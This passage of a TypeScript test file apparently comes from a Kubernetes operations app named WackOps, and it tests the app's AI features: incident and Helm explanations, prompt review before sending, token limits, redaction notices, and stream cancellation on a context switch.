      const result = { summary: '', citations: [], drafts: [], followUps: ['Which is worst?'], rawMarkdown: 'One.' };
      const payload = { type: 'completed', result, usage: null, durationMs: 1, end: 'finished' };
      onEvent({ streamId: 's', contextId: sent[0]!.contextId, generation: 1, payload } as never);
      return 's';
    };
    cleanup();
    const context = (await base.listContexts())[0]!;
    const lens = (scope: NamespaceScope) => (
      <IncidentLensView
        context={context}
        generation={1}
        scope={scope}
        aiAvailability="ready"
        onSelectResource={() => {}}
      />
    );
    const { rerender } = render(lens({ kind: 'allNamespaces' }));
    fireEvent.click(await screen.findByRole('button', { name: 'Check Cluster' }));
    fireEvent.click(await screen.findByRole('button', { name: 'Which is worst?' }));
    await waitFor(() => expect(sent).toHaveLength(2));
    expect(sent[1]!.taskKind).toBe('askQuestion');
    expect(sent[1]!.userPrompt).toMatch(/^Which is worst\? .*Could not read: Jobs\./);
    expect(sent[0]).toMatchObject({ taskKind: 'checkCluster', attachments: [{ kind: 'clusterOverview' }, {}] });
    const [overview, incidents, conversation] = sent[1]!.attachments;
    expect([overview, incidents]).toEqual(sent[0]!.attachments);
    expect(incidents).toMatchObject({ kind: 'incidents', findings: [{ title: 'Pod CrashLoopBackOff' }] });
    expect(conversation).toMatchObject({ kind: 'conversation', turns: [{ answer: 'One.' }] });
    expect(JSON.stringify(conversation)).not.toContain('Could not read');

    // Another namespace is another subject
    await waitFor(() => expect(screen.getAllByText('One.')).toHaveLength(2));
    expect(screen.getByRole('button', { name: 'Ask again' })).toBeInTheDocument();
    rerender(lens({ kind: 'single', namespace: 'billing' }));
    await waitFor(() => expect(screen.queryByText('One.')).not.toBeInTheDocument());
    expect(screen.queryByText('Earlier in this conversation')).not.toBeInTheDocument();
  });

  it('reads the findings again for each question, and only for the scope of the click', async () => {
    const base = buildMinimalMockApi({});
    const pod = (name: string, namespace: string) => ({
      contextId: 'ctx-a',
      apiVersion: 'v1',
      kind: 'Pod',
      plural: 'pods',
      namespace,
      name,
      uid: `${namespace}/${name}`,
      resourceVersion: null,
    });
    const finding = (name: string, namespace: string) =>
      ({
        id: `${namespace}/${name}`,
        category: 'incident',
        severity: 'critical',
        title: `Crash in ${namespace}`,
        summary: '',
        evidence: [],
        guidance: '',
        target: pod(name, namespace),
      }) as unknown as IncidentFinding;
    // An event about a deleted object has its own uid
    const again = finding('db', 'prod');
    again.id = 'again';
    again.title = 'Event';
    again.target.uid = 'event-uid';
    const { getIncidents } = base;
    const loads: (() => void)[] = [];
    base.getIncidents = async (...args) => {
      await new Promise<void>((resolve) => loads.push(resolve));
      const scope = args[2];
      const findings =
        scope.kind === 'single' ? [finding('only', scope.namespace)] : [finding('db', 'staging'), finding('db', 'prod'), again];
      return { ...(await getIncidents(...args)), data: { findings, unread: [] } };
    };
    base.getResourceDetail = async () => {
      throw new Error('pod is gone');
    };
    const sent: PrepareAiPromptRequest[] = [];
    base.prepareAiPrompt = async (req) => {
      sent.push(req);
      return { ...req, manifestId: 'm', egressPolicy: 'allow', endpointHost: 'h', attachments: [] } as never;
    };
    base.sendAiPrompt = async (_id, onEvent) => {
      const cite = (targetLabel: string, resourceNamespace: string | null) => ({
        tag: `[${targetLabel}]`,
        kind: 'resource',
        targetLabel,
        resourceKind: 'Pod',
        resourceName: 'db',
        resourceNamespace,
        verified: true,
      });
      const citations = [cite('Which db', null), cite('The prod db', 'prod')];
      const result = { summary: '', citations, drafts: [], followUps: [], rawMarkdown: 'Down.' };
      const payload = { type: 'completed', result, usage: null, durationMs: 1, end: 'finished' };
      onEvent({ streamId: 's', contextId: context.id, generation: sent.at(-1)!.generation, payload } as never);
      return 's';
    };
    setApiClientForTesting(base);
    const context = (await base.listContexts())[0]!;
    const onSelectResource = vi.fn();
    const onCheckHandled = vi.fn();
    const lens = (
      scope: NamespaceScope,
      checkRequested = false,
      aiAvailability: 'ready' | 'disabled' = 'ready',
      generation = 1,
    ) => (
      <IncidentLensView
        context={context}
        generation={generation}
        scope={scope}
        aiAvailability={aiAvailability}
        checkRequested={checkRequested}
        onCheckHandled={onCheckHandled}
        onSelectResource={onSelectResource}
      />
    );
    const finish = () => act(async () => loads.splice(0).forEach((done) => done()));
    const all = { kind: 'allNamespaces' } as const;
    const checked = render(lens(all, true));
    const { rerender } = checked;
    expect(onCheckHandled).toHaveBeenCalledTimes(1);
    await act(async () => {});
    // The view and the check-up share one read
    expect(loads).toHaveLength(1);

    // Another namespace drops the check-up, and coming back does not start it again
    rerender(lens({ kind: 'single', namespace: 'payments' }));
    await finish();
    await screen.findByText('Crash in payments');
    expect(screen.getByRole('button', { name: 'Check Namespace' })).toBeInTheDocument();
    rerender(lens(all));
    fireEvent.click(screen.getByRole('button', { name: /Re-analyze|Analyzing/ }));
    expect(screen.queryByText('Crash in payments')).not.toBeInTheDocument();
    await finish();
    await screen.findByText('Crash in prod');
    expect(sent).toEqual([]);

    // The click reads again, while the earlier findings stay in view
    fireEvent.click(screen.getByRole('button', { name: 'Check Cluster' }));
    await waitFor(() => expect(loads).toHaveLength(1));
    expect(screen.getByText('Crash in prod')).toBeInTheDocument();
    expect(sent).toEqual([]);
    await finish();
    await screen.findByText('Down.');
    expect(sent[0]!.attachments).toContainEqual({
      kind: 'incidents',
      findings: [finding('db', 'staging'), finding('db', 'prod'), again],
    });
    expect(screen.getByRole('list', { name: 'Missing from this question' })).toHaveTextContent(
      'Pod db could not be read, so its logs may be missing. pod is gone',
    );

    // A name that exists twice is not guessed
    fireEvent.click(screen.getByRole('button', { name: 'Which db' }));
    expect(onSelectResource).not.toHaveBeenCalled();
    const filter = screen.getByLabelText(/filter/i, { selector: 'input' });
    expect(filter).toHaveValue('db');
    expect(filter).toHaveFocus();
    fireEvent.click(screen.getByRole('button', { name: 'The prod db' }));
    expect(onSelectResource).toHaveBeenCalledWith(pod('db', 'prod'));

    // A cited log line opens its Pod
    const cited = { tag: '[Log L1]', kind: 'log', targetLabel: 'Log L1', logSeq: 1, verified: true };
    const crash = { name: 'db', state: 'Waiting', reason: 'CrashLoopBackOff', restarts: 3 };
    base.getResourceDetail = async (resourceRef) =>
      ({
        data: { summary: { resourceRef, kind: 'Pod', containers: [crash] }, conditions: [] },
      }) as never;
    base.fetchPodLogs = async () => [{ seq: 1, timestamp: null, text: 'panic' }] as never;
    const { sendAiPrompt } = base;
    base.sendAiPrompt = (id, onEvent) =>
      sendAiPrompt(id, (event) => {
        if (event.payload.type === 'completed') event.payload.result.citations = [cited as never];
        onEvent(event);
      });
    fireEvent.click(screen.getByRole('button', { name: 'Check Cluster' }));
    await waitFor(() => expect(loads).toHaveLength(1));
    await finish();
    fireEvent.click(await screen.findByRole('button', { name: 'Log L1' }));
    expect(onSelectResource).toHaveBeenLastCalledWith(pod('db', 'staging'));
    expect(sent).toHaveLength(2);

    // Old findings are shown, but not sent
    const { getIncidents: live } = base;
    base.getIncidents = async (...args) => ({ ...(await live(...args)), state: 'stale' });
    fireEvent.click(screen.getByRole('button', { name: 'Check Cluster' }));
    await waitFor(() => expect(loads).toHaveLength(1));
    await finish();
    const failure = await screen.findByText(/The findings could not be read, so nothing was sent to the AI/);
    expect(failure).toHaveTextContent('Check the connection to the cluster and retry.');
    expect(failure).not.toHaveTextContent('Error:');
    expect(screen.getByText('Crash in prod')).toBeInTheDocument();
    expect(sent).toHaveLength(2);

    // A retry reads again, with the connection of now
    const generations: number[] = [];
    base.getIncidents = async (...args) => {
      generations.push(args[1]);
      return live(...args);
    };
    checked.rerender(lens(all, false, 'ready', 2));
    await finish();
    fireEvent.click(screen.getByRole('button', { name: 'Retry' }));
    await waitFor(() => expect(loads).toHaveLength(1));
    await finish();
    await screen.findByText('Down.');
    expect(generations).toEqual([2, 2]);
    expect(sent[2]).toMatchObject({ generation: 2, taskKind: 'checkCluster', attachments: [{}, { kind: 'incidents' }, {}] });
    base.getIncidents = live;

    cleanup();
    render(lens(all, true, 'disabled'));
    await finish();
    await screen.findByText('Crash in prod');
    expect(sent).toHaveLength(3);
  });

  it.each(['Access', 'Incident Lens'])('reviews the context in %s before each answer', async (page) => {
    const limits: unknown[] = [];
    const base = buildMinimalMockApi({});
    base.prepareAiPrompt = async (req) =>
      ({
        ...req,
        question: limits.push(req.maxContextTokens),
        roomierLimit: 12288,
        manifestId: 'm',
        egressPolicy: 'ask',
        endpointHost: 'h',
        attachments: [{ id: 'a', label: 'Roles', included: true, truncated: true }],
        warnings: [],
        redactionStats: {},
        estimatedTokens: 1,
        maxContextTokens: 8192,
      }) as never;
    base.sendAiPrompt = async (_id, onEvent) => {
      const result = { summary: '', citations: [], drafts: [], followUps: [], rawMarkdown: 'All good.' };
      const payload = { type: 'completed', result, usage: null, durationMs: 1, end: 'finished' };
      onEvent({ streamId: 's', contextId: 'ctx-a', generation: 1, payload } as never);
      return 's';
    };
    setApiClientForTesting(base);
    const shared = {
      context: { ...(await base.listContexts())[0]!, id: 'ctx-a' },
      generation: 1,
      aiAvailability: 'ready' as const,
      onSelectResource: () => {},
    };
    if (page === 'Access') {
      render(
        <RbacView
          {...shared}
          scope={{ kind: 'single', namespace: 'shop' }}
          writeModeActive={false}
          selectedUid={null}
          density="comfortable"
          onPreviewMutation={() => {}}
          onOpenDiagnostics={() => {}}
        />,
      );
    } else {
      render(<IncidentLensView {...shared} scope={{ kind: 'allNamespaces' }} />);
    }
    fireEvent.click(await screen.findByRole('button', { name: /^(Who can do what in shop\?|Check Cluster)$/ }));
    fireEvent.click(await screen.findByRole('button', { name: 'Allow 12,288 tokens' }));
    await waitFor(() => expect(limits).toEqual([undefined, 12288]));
    fireEvent.click(await screen.findByRole('button', { name: 'Send to h' }));
    await screen.findByText('All good.');
    expect(screen.getByRole('button', { name: 'Review and ask again' })).toBeInTheDocument();
    expect(screen.getByText('The AI did not see everything. Shortened: Roles.')).toBeInTheDocument();
    fireEvent.click(screen.getByRole('button', { name: 'Review and ask again with up to 12,288 tokens' }));
    expect(await screen.findByRole('button', { name: 'Send to h' })).toBeEnabled();
    expect(screen.queryByText('All good.')).not.toBeInTheDocument();
  });

  it('keeps the Helm answer when the namespace changes, but not a release that is gone', async () => {
    const release = (namespace: string, revision = 3) =>
      ({ name: 'web', namespace, revision, status: 'deployed', chartName: 'c', chartVersion: '1' }) as HelmReleaseSummary;
    let releases = [release('billing', 7), release('shop')];
    let allowed = true;
    const base = buildMinimalMockApi({});
    const { listHelmReleases } = base;
    const list = vi.fn(async (...args: Parameters<WackOpsApi['listHelmReleases']>) => ({
      ...(await listHelmReleases(...args)),
      state: allowed ? ('live' as const) : ('unauthorized' as const),
      data: allowed
        ? {
            releases: releases.filter((r) => args[2].kind !== 'single' || args[2].namespace === r.namespace),
            decodeWarnings: [],
            modeLabel: 'View-only',
          }
        : null,
    }));
    base.listHelmReleases = list;
    base.listHelmRevisions = async () => [3, 2].map((n) => release('shop', n));
    let prepared: (() => void) | null = null;
    base.prepareAiPrompt = async (req) => {
      await new Promise<void>((resolve) => (prepared = resolve));
      return ({
        ...req,
        manifestId: 'm',
        egressPolicy: 'ask',
        endpointHost: 'h',
        attachments: [{ id: 'd', label: 'Diff', included: true, truncated: true }],
        warnings: [],
        redactionStats: {},
        estimatedTokens: 1,
        maxContextTokens: 8192,
      }) as never;
    };
    base.sendAiPrompt = async (_id, onEvent) => {
      const payload = { type: 'delta', text: 'It changes the image.' };
      onEvent({ streamId: 's', contextId: 'ctx-a', generation: 1, payload } as never);
      return 's';
    };
    const cancel = vi.fn(async () => {});
    base.cancelAiAnalysis = cancel;
    setApiClientForTesting(base);
    const context = { ...(await base.listContexts())[0]!, id: 'ctx-a' };
    const view = (generation: number, scope: NamespaceScope) => (
      <HelmView context={context} generation={generation} scope={scope} aiAvailability="ready" onOpenRbac={() => {}} />
    );
    const { rerender } = render(view(1, { kind: 'allNamespaces' }));
    const choose = async () => fireEvent.click((await screen.findByText('shop')).closest('tr')!);
    await choose();
    expect(await screen.findByText(/\(rev 3\)/)).toHaveTextContent('shop/web');
    // Without a question, a release outside of the namespace closes
    rerender(view(1, { kind: 'single', namespace: 'payments' }));
    await waitFor(() => expect(screen.queryByText(/\(rev 3\)/)).not.toBeInTheDocument());
    rerender(view(1, { kind: 'allNamespaces' }));
    await choose();
    const button = await screen.findByRole('button', { name: 'Explain Upgrade Risk' });
    await waitFor(() => expect(button).toBeEnabled());
    fireEvent.click(button);
    // Also while the question is still being prepared
    await waitFor(() => expect(prepared).not.toBeNull());
    rerender(view(1, { kind: 'single', namespace: 'payments' }));
    await waitFor(() => expect(screen.queryByText('billing')).not.toBeInTheDocument());
    await act(async () => prepared!());
    fireEvent.click(await screen.findByRole('button', { name: 'Send to h' }));
    await screen.findByText('It changes the image.');
    expect(screen.getByText('The AI did not see everything. Shortened: Diff.')).toBeInTheDocument();

    rerender(view(2, { kind: 'single', namespace: 'shop' }));
    await waitFor(() => expect(screen.queryByText('billing')).not.toBeInTheDocument());
    allowed = false;
    list.mockClear();
    rerender(view(2, { kind: 'allNamespaces' }));
    await waitFor(() => expect(list).toHaveBeenCalled());
    await act(async () => {});
    expect(screen.getByText('It changes the image.')).toBeInTheDocument();
    allowed = true;
    rerender(view(3, { kind: 'single', namespace: 'payments' }));
    await waitFor(() => expect(screen.queryByRole('cell', { name: 'web' })).not.toBeInTheDocument());
    expect(screen.getByText('It changes the image.')).toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'Stop generating' })).toBeInTheDocument();
    expect(cancel).not.toHaveBeenCalled();
    fireEvent.click(screen.getByRole('button', { name: 'Stop generating' }));
    expect(await screen.findByRole('button', { name: 'Review and ask again' })).toBeInTheDocument();

    // Back in scope, but uninstalled
    releases = [release('billing', 7)];
    rerender(view(4, { kind: 'allNamespaces' }));
    await waitFor(() => expect(screen.queryByText('It changes the image.')).not.toBeInTheDocument());
    expect(screen.queryByText(/\(rev \d\)/)).not.toBeInTheDocument();
    // An upgrade shows in the open release
    releases = [release('billing', 7), release('shop')];
    rerender(view(5, { kind: 'allNamespaces' }));
    await choose();
    releases = [release('billing', 7), release('shop', 4)];
    rerender(view(6, { kind: 'allNamespaces' }));
    expect(await screen.findByText(/\(rev 4\)/)).toHaveTextContent('shop/web');
  });

  it('keeps a Helm conversation to the release and the revisions that are shown', async () => {
    const sent: PrepareAiPromptRequest[] = [];
    const release = (name: string, revision = 3) =>
      ({ name, namespace: 'shop', revision, status: 'deployed', chartName: 'c', chartVersion: '1' }) as HelmReleaseSummary;
    const base = buildMinimalMockApi({});
    const { listHelmReleases, diffHelmRevisions } = base;
    base.listHelmReleases = async (...args) => ({
      ...(await listHelmReleases(...args)),
      data: { releases: [release('web'), release('db')], decodeWarnings: [], modeLabel: 'View-only' },
    });
    base.listHelmRevisions = async (_context, _namespace, name) => [3, 2, 1].map((n) => release(name, n));
    base.diffHelmRevisions = async (...args) => ({
      ...(await diffHelmRevisions(...args)),
      fromRevision: args[3],
      toRevision: args[4],
    });
    base.prepareAiPrompt = async (req) => {
      sent.push(req);
      return { ...req, manifestId: 'm', egressPolicy: 'allow', endpointHost: 'h', attachments: [] } as never;
    };
    base.sendAiPrompt = async (_id, onEvent) => {
      const rawMarkdown = `Answer ${sent.length}.`;
      const result = { summary: '', citations: [], drafts: [], followUps: ['What breaks?'], rawMarkdown };
      const payload = { type: 'completed', result, usage: null, durationMs: 1, end: 'finished' };
      onEvent({ streamId: 's', contextId: sent[0]!.contextId, generation: 1, payload } as never);
      return 's';
    };
    setApiClientForTesting(base);
    render(
      <HelmView
        context={(await base.listContexts())[0]!}
        generation={1}
        scope={{ kind: 'allNamespaces' }}
        aiAvailability="ready"
        onOpenRbac={() => {}}
      />,
    );
    const explain = async () => {
      const button = await screen.findByRole('button', { name: 'Explain Upgrade Risk' });
      await waitFor(() => expect(button).toBeEnabled());
      fireEvent.click(button);
    };
    fireEvent.click(await screen.findByText('web'));
    await explain();
    for (const n of [1, 2]) {
      await screen.findByText(`Answer ${n}.`);
      fireEvent.click(screen.getByRole('button', { name: 'What breaks?' }));
    }
    await screen.findByText('Answer 3.');
    expect(sent[2]!.attachments.map((a) => a.kind)).toEqual(['helmDiff', 'conversation']);
    expect(sent[2]!.attachments[1]).toMatchObject({ turns: [{ answer: 'Answer 1.' }, { answer: 'Answer 2.' }] });

    let compared = () => {};
    const compare = base.diffHelmRevisions;
    base.diffHelmRevisions = async (...args) => {
      await new Promise<void>((resolve) => (compared = resolve));
      return compare(...args);
    };
    fireEvent.change(screen.getByLabelText(/From/), { target: { value: '1' } });
    await waitFor(() => expect(screen.queryByText('Answer 3.')).not.toBeInTheDocument());
    // The old comparison is still there, but no longer the one that was chosen
    expect(screen.getByRole('button', { name: 'Explain Upgrade Risk' })).toBeDisabled();
    await act(async () => compared());
    await explain();
    await screen.findByText('Answer 4.');
    expect(sent[3]!.attachments).toMatchObject([{ kind: 'helmDiff', fromRevision: 1, toRevision: 3 }]);
    fireEvent.click(screen.getByText('db'));
    await waitFor(() => expect(screen.queryByText('Answer 4.')).not.toBeInTheDocument());
  });

  it('regenerating under the ask policy shows the new prompt for review instead of sending it', async () => {
    const sendSpy = vi.fn(async () => 'stream-1');
    const prepareSpy = vi.fn(
      async () =>
        ({ manifestId: 'man', contextId: 'ctx-a', generation: 5, egressPolicy: 'ask' }) as PreparedPromptManifest,
    );
    setApiClientForTesting(buildMinimalMockApi({ prepareAiPrompt: prepareSpy, sendAiPrompt: sendSpy }));
    const { result } = renderHook(() => useAiSession('ctx-a', 5));
    await act(async () => {
      await result.current.prepare({
        contextId: 'ctx-a',
        generation: 5,
        taskKind: 'diagnoseIncident',
        userPrompt: 'Explain',
        attachments: [],
      });
    });
    await act(async () => {
      await result.current.sendManifest(result.current.state.manifest!);
    });
    expect(sendSpy).toHaveBeenCalledTimes(1);

    await act(async () => {
      await result.current.stopStream();
    });
    expect(result.current.state.stopped).toBe(true);

    await act(async () => {
      await result.current.regenerate();
    });
    expect(result.current.state.stopped).toBe(false);
    expect(prepareSpy).toHaveBeenCalledTimes(2);
    expect(sendSpy).toHaveBeenCalledTimes(1);
    expect(result.current.state.manifestConsumed).toBe(false);

    prepareSpy.mockImplementation(
      async () =>
        ({ manifestId: 'man', contextId: 'ctx-a', generation: 5, egressPolicy: 'allow' }) as PreparedPromptManifest,
    );
    // Its button promised a review, so the new policy counts from the next question
    await act(async () => {
      await result.current.regenerate();
    });
    expect(sendSpy).toHaveBeenCalledTimes(1);
    await act(async () => {
      await result.current.regenerate();
    });
    expect(sendSpy).toHaveBeenCalledTimes(2);

    // Sending it once more replaces the running answer
    await act(async () => {
      await result.current.sendManifest(result.current.state.manifest!);
    });
    expect(result.current.state).toMatchObject({ streaming: true, stopped: false });
  });

  it('stops an answer that has no stream id yet, and does not call a complete answer incomplete', async () => {
    let emit: (payload: unknown) => void = () => {};
    let started: (id: string) => void = () => {};
    const cancelAiAnalysis = vi.fn(async (_id: string) => {});
    setApiClientForTesting(
      buildMinimalMockApi({
        cancelAiAnalysis,
        sendAiPrompt: (_id: string, onEvent: (event: AiStreamEnvelope) => void) => {
          emit = (payload) => onEvent({ streamId: 's', contextId: 'ctx-a', generation: 5, payload } as AiStreamEnvelope);
          return new Promise<string>((resolve) => (started = resolve));
        },
      }),
    );
    const { result } = renderHook(() => useAiSession('ctx-a', 5));
    const manifest = { manifestId: 'm', contextId: 'ctx-a', generation: 5 } as PreparedPromptManifest;
    const send = () => act(async () => void result.current.sendManifest(manifest));
    const stop = () => act(async () => void (await result.current.stopStream()));

    await send();
    await stop();
    await act(async () => {
      emit({ type: 'started' });
      started('early');
    });
    expect(cancelAiAnalysis).toHaveBeenCalledExactlyOnceWith('early');
    expect(result.current.state).toMatchObject({ streaming: false, stopped: true });

    // The next one is not stopped by that
    await send();
    await act(async () => started('next'));
    expect(cancelAiAnalysis).toHaveBeenCalledTimes(1);
    expect(result.current.state).toMatchObject({ streaming: true, stopped: false });
    await stop();
    expect(cancelAiAnalysis).toHaveBeenLastCalledWith('next');
    const answer = { summary: '', citations: [], drafts: [], followUps: [], rawMarkdown: 'Done.' };
    act(() => emit({ type: 'completed', result: answer, usage: null, durationMs: 1, end: 'finished' }));
    expect(result.current.state).toMatchObject({ streaming: false, stopped: false, answerEnd: 'finished' });
  });

  it('keeps the conversation on a retry, and asks the shown question after a cancelled one', async () => {
    const sent: PrepareAiPromptRequest[] = [];
    setApiClientForTesting(
      buildMinimalMockApi({
        prepareAiPrompt: async (req: PrepareAiPromptRequest) => {
          sent.push(req);
          return { ...req, manifestId: 'm', egressPolicy: 'allow' } as unknown as PreparedPromptManifest;
        },
        sendAiPrompt: async (_id: string, onEvent: (event: AiStreamEnvelope) => void) => {
          const result = { summary: '', citations: [], drafts: [], followUps: [], rawMarkdown: 'Down.' };
          const payload = { type: 'completed', result, usage: null, durationMs: 1, end: 'finished' };
          onEvent({ streamId: 's', contextId: 'ctx-a', generation: 5, payload } as unknown as AiStreamEnvelope);
          return 's';
        },
      }),
    );
    const { result } = renderHook(() => useAiSession('ctx-a', 5));
    const ask = (userPrompt: string) => async () => ({
      request: { contextId: 'ctx-a', generation: 5, taskKind: 'askQuestion' as const, userPrompt, attachments: [] },
      question: userPrompt,
      gaps: [],
    });
    const session = () => result.current;
    await act(async () => void (await session().prepare(ask('First?'))));

    let fails = true;
    const unsteady = async () => {
      if (fails) throw new Error('offline');
      return ask('Second?')();
    };
    await act(async () => void (await session().prepare(unsteady, { mode: 'followUp' })));
    expect(session().state.errorDetail).not.toBeNull();
    fails = false;
    await act(() => session().regenerate());
    const turns = [{ question: 'First?', answer: 'Down.' }];
    expect(sent[1]).toMatchObject({ userPrompt: 'Second?', attachments: [{ kind: 'conversation', turns }] });

    // Two clicks before the view changes
    const never = () => new Promise<never>(() => {});
    await act(async () => {
      void session().prepare(never, { mode: 'followUp' });
      void session().prepare(never, { mode: 'followUp' });
    });
    await act(() => session().cancelQuestion());
    expect(session().state).toMatchObject({ question: 'Second?', preparing: false });
    await act(async () => void session().regenerate());
    expect(sent).toHaveLength(3);
    expect(sent[2]).toEqual(sent[1]);
  });

  it('explains the limit before sending, and lets the user leave out what does not fit', () => {
    const manifest = {
      egressPolicy: 'ask',
      endpointHost: 'h',
      attachments: [{ id: 'm', label: 'Map', included: false, leftOut: true }],
      warnings: [],
      estimatedTokens: 1900,
      maxContextTokens: 2048,
      roomierLimit: 3072,
      redactionStats: {},
    } as unknown as PreparedPromptManifest;
    const onToggle = vi.fn();
    const onRaise = vi.fn();
    const view = (m: PreparedPromptManifest, preparing = false) => (
      <AiContextManifest manifest={m} preparing={preparing} onToggleAttachment={onToggle} onToggleScrubPii={() => {}} onRaiseLimit={onRaise} onSend={() => {}} />
    );
    const { rerender } = render(view(manifest));
    const send = screen.getByRole('button', { name: 'Send to h' });
    expect(send).toHaveAccessibleDescription(/not see everything within 2,048 tokens.*Left out: Map\..*model must support/);
    const map = screen.getByRole('checkbox', { name: /Map/ });
    expect(map).toBeChecked();
    fireEvent.click(map);
    expect(onToggle).toHaveBeenCalledWith('m', false);
    fireEvent.click(screen.getByRole('button', { name: 'Allow 3,072 tokens' }));
    expect(onRaise).toHaveBeenCalledWith(3072);
    expect(screen.getByRole('button', { name: /Context to send/ })).toHaveFocus();
    rerender(view(manifest, true));
    expect(screen.getByRole('button', { name: 'Allow 3,072 tokens' })).toBeDisabled();

    rerender(view({ ...manifest, roomierLimit: null }));
    expect(screen.getByText(/the most that WackOps sends at once/)).toBeInTheDocument();
    expect(screen.queryByRole('button', { name: /^Allow/ })).not.toBeInTheDocument();

    rerender(view({ ...manifest, attachments: [], estimatedTokens: 2100 }));
    expect(screen.getByText('This is more than the limit of 2,048 tokens.')).toBeInTheDocument();
    rerender(view({ ...manifest, attachments: [] }));
    expect(send).not.toHaveAccessibleDescription();
  });

  it('says before sending which names and addresses the AI server will see', () => {
    const manifest = {
      egressPolicy: 'ask',
      endpointClass: 'loopback',
      endpointHost: '127.0.0.1',
      attachments: [],
      warnings: [],
      estimatedTokens: 1,
      maxContextTokens: 8192,
      roomierLimit: null,
      redactionStats: {},
      scrubNetworkAndPii: false,
    } as unknown as PreparedPromptManifest;
    const noop = () => {};
    const view = (m: PreparedPromptManifest) => (
      <AiContextManifest manifest={m} preparing={false} onToggleAttachment={noop} onToggleScrubPii={noop} onRaiseLimit={noop} onSend={noop} />
    );
    const { rerender, unmount } = render(view(manifest));
    expect(screen.getByText(/names and addresses are sent as they are/)).toBeInTheDocument();
    const masking = screen.getByRole('checkbox', { name: /Pseudonymize/ });
    expect(masking).toHaveAccessibleDescription(/sent as they are/);

    rerender(view({ ...manifest, scrubNetworkAndPii: true }));
    expect(screen.queryByText(/sent as they are/)).not.toBeInTheDocument();
    expect(screen.getByText(/Names of resources.* after a space stay visible/)).toBeInTheDocument();
    unmount();

    render(
      <AiSettingsSection
        contexts={[]}
        settings={defaultAiSettings(true)}
        profiles={[sampleProfile()]}
        contextPolicies={[]}
        onRefreshAiState={async () => {}}
      />,
    );
    expect(screen.getByRole('checkbox', { name: /Pseudonymize/ })).toHaveAccessibleDescription(
      /Names of resources.* not masked.* set to Allow, requests are sent right away/,
    );
  });

  it('drops stale (contextId, generation) SSE chunks and cancels active streams on context switch', async () => {
    let capturedEmit: ((env: AiStreamEnvelope) => void) | null = null;
    const cancelSpy = vi.fn(async () => {});

    const manifest: PreparedPromptManifest = {
      manifestId: 'man-1',
      contextId: 'ctx-a',
      contextName: 'Cluster A',
      generation: 5,
      taskKind: 'diagnoseIncident',
      profileId: 'prof-1',
      profileName: 'Local Ollama',
      model: 'qwen2.5',
      endpointHost: '127.0.0.1',
      endpointClass: 'loopback',
      allowInsecureLanHttp: false,
      egressPolicy: 'allow',
      isProductionContext: false,
      scrubNetworkAndPii: false,
      userPromptRedacted: 'Explain',
      questionShortened: false,
      hiddenNames: [],
      attachments: [],
      totalBytes: 100,
      estimatedTokens: 32,
      maxContextTokens: 8192,
      roomierLimit: null,
      redactionStats: {
        secretsBlocked: 0,
        envValues: 0,
        jwts: 0,
        vendorKeys: 0,
        pemBlocks: 0,
        urlCreds: 0,
        headers: 0,
        highEntropy: 0,
        ipsHostsPii: 0,
        strippedK8sFields: 0,
      },
      warnings: [],
      createdAt: new Date().toISOString(),
    };

    setApiClientForTesting(
      buildMinimalMockApi({
        prepareAiPrompt: async () => manifest,
        sendAiPrompt: async (_mid, onEvent) => {
          capturedEmit = onEvent;
          return 'stream-xyz';
        },
        cancelAiAnalysis: cancelSpy,
      }),
    );

    function Harness({ ctxId, gen }: { ctxId: string; gen: number }) {
      const session = useAiSession(ctxId, gen);
      return (
        <div>
          <button
            type="button"
            onClick={() =>
              void session.prepare({
                contextId: ctxId,
                generation: gen,
                taskKind: 'diagnoseIncident',
                userPrompt: 'Explain',
                attachments: [],
              })
            }
          >
            Start
          </button>
          <div data-testid="stream-text">{session.state.streamText}</div>
        </div>
      );
    }

    const { rerender } = render(<Harness ctxId="ctx-a" gen={5} />);
    fireEvent.click(screen.getByRole('button', { name: 'Start' }));

    await waitFor(() => {
      expect(capturedEmit).not.toBeNull();
    });

    // Matching chunk accepted; stale context & generation chunks MUST be dropped
    act(() => {
      capturedEmit!({
        streamId: 'stream-xyz',
        manifestId: 'man-1',
        contextId: 'ctx-a',
        generation: 5,
        seq: 1,
        payload: { type: 'delta', text: 'Valid chunk. ' },
      });
      capturedEmit!({
        streamId: 'stream-xyz',
        manifestId: 'man-1',
        contextId: 'ctx-OTHER',
        generation: 5,
        seq: 2,
        payload: { type: 'delta', text: 'LEAKED_OTHER_CTX' },
      });
      capturedEmit!({
        streamId: 'stream-xyz',
        manifestId: 'man-1',
        contextId: 'ctx-a',
        generation: 4,
        seq: 3,
        payload: { type: 'delta', text: 'LEAKED_STALE_GEN' },
      });
    });

    await waitFor(() => {
      expect(screen.getByTestId('stream-text').textContent).toBe('Valid chunk. ');
    });

    // Switching context cancels active stream immediately and clears volatile text
    rerender(<Harness ctxId="ctx-b" gen={6} />);
    await waitFor(() => {
      expect(cancelSpy).toHaveBeenCalledWith('stream-xyz');
      expect(screen.getByTestId('stream-text').textContent).toBe('');
    });
  });

  it('does not carry a prompt or AI drafts over to the next resource', async () => {
    const pod = (name: string): ResourceRef => ({
      contextId: 'ctx-1',
      apiVersion: 'v1',
      kind: 'Pod',
      plural: 'pods',
      namespace: 'default',
      name,
      uid: `uid-${name}`,
      resourceVersion: '1',
    });
    const mock = buildMinimalMockApi({
      getResourceDetail: async (target, generation) => ({
        contextId: target.contextId,
        generation,
        scope: { kind: 'clusterScoped' },
        state: 'live',
        data: {
          summary: {
            resourceRef: target,
            statusLabel: 'Running',
            health: 'healthy',
            createdAt: null,
            ageSeconds: null,
            labels: {},
            annotations: {},
            ownerRefs: [],
            summaryFields: {},
            containers: [],
            selector: {},
            configRefs: [],
            ingressBackends: [],
          },
          yaml: `name: ${target.name}`,
          conditions: [],
          events: [],
          eventsError: null,
          secretKeys: null,
          configData: null,
          metricsNote: '',
          usesGpu: false,
        } as unknown as ResourceDetail,
        lastSuccessAt: null,
        error: null,
        durationMs: 1,
      }),
      prepareAiPrompt: async (req) =>
        ({
          manifestId: 'man',
          contextId: req.contextId,
          generation: req.generation,
          egressPolicy: 'allow',
        }) as PreparedPromptManifest,
      sendAiPrompt: async (_id, onEvent) => {
        onEvent({
          streamId: 's',
          contextId: 'ctx-1',
          generation: 1,
          payload: {
            type: 'completed',
            result: {
              summary: 'Done',
              rootCauseHypotheses: [],
              recommendedChecks: [],
              citations: [],
              followUps: [],
              drafts: [
                {
                  kind: 'applyYamlPatch',
                  title: 'Patch',
                  rationale: '',
                  target: pod('first'),
                  yamlContent: 'name: first-patched',
                },
                {
                  kind: 'diagnosticExec',
                  title: 'Check',
                  rationale: '',
                  namespace: 'default',
                  podName: 'first',
